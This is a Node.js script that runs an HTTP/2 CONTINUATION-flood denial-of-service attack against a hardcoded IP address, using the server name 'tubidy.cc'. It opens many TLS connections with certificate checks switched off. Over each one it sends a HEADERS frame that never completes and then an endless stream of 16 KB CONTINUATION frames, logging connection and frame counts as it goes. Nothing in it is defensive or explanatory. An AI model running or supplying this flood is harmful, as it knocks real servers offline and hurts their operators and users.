import tls from 'node:tls';
const host = process.argv[2] || '51.222.249.133';
const nconn = Number(process.argv[3] || 30);
const dur = Number(process.argv[4] || 45);
const end = Date.now() + dur * 1000;
let frames = 0, conns = 0;
const settings = Buffer.from('000000040000000000', 'hex');
const win = Buffer.from('00000408000000007fffffff', 'hex');
const hpack = Buffer.from('82878441097475626964792e6363', 'hex');
function frame(type, flags, stream, payload) { const h = Buffer.alloc(9); h.writeUIntBE(payload.length, 0, 3); h[3] = type; h[4] = flags; h.writeUInt32BE(stream, 5); return Buffer.concat([h, payload]); }
const headers = frame(0x1, 0x1, 1, hpack);
const payload = Buffer.alloc(16384, 0x41);
const cont = frame(0x9, 0x0, 1, payload);
function open() {
  if (Date.now() > end) return;
  const s = tls.connect({ host, port: 443, servername: 'tubidy.cc', rejectUnauthorized: false, ALPNProtocols: ['h2'] }, () => {
    conns++;
    s.write(Buffer.from('PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n'));
    s.write(settings); s.write(win); s.write(headers);
    const pump = () => { if (Date.now() > end) { try { s.destroy(); } catch (e) {} return; } frames++; if (!s.write(cont)) s.once('drain', pump); else setImmediate(pump); };
    pump();
  });
  s.on('error', () => {});
  s.on('close', () => { if (Date.now() < end) setTimeout(open, 20); });
  s.on('data', () => {});
}
for (let i = 0; i < nconn; i++) open();

setInterval(() => { console.log('h2cont progress sent=' + (typeof sent!=='undefined'?sent:0) + ' resets=' + (typeof resets!=='undefined'?resets:0) + ' frames=' + (typeof frames!=='undefined'?frames:0) + ' conns=' + (typeof conns!=='undefined'?conns:0)); }, 4000);
setTimeout(() => { console.log('h2cont conns=' + conns + ' frames=' + frames); process.exit(0); }, dur * 1000 + 800);
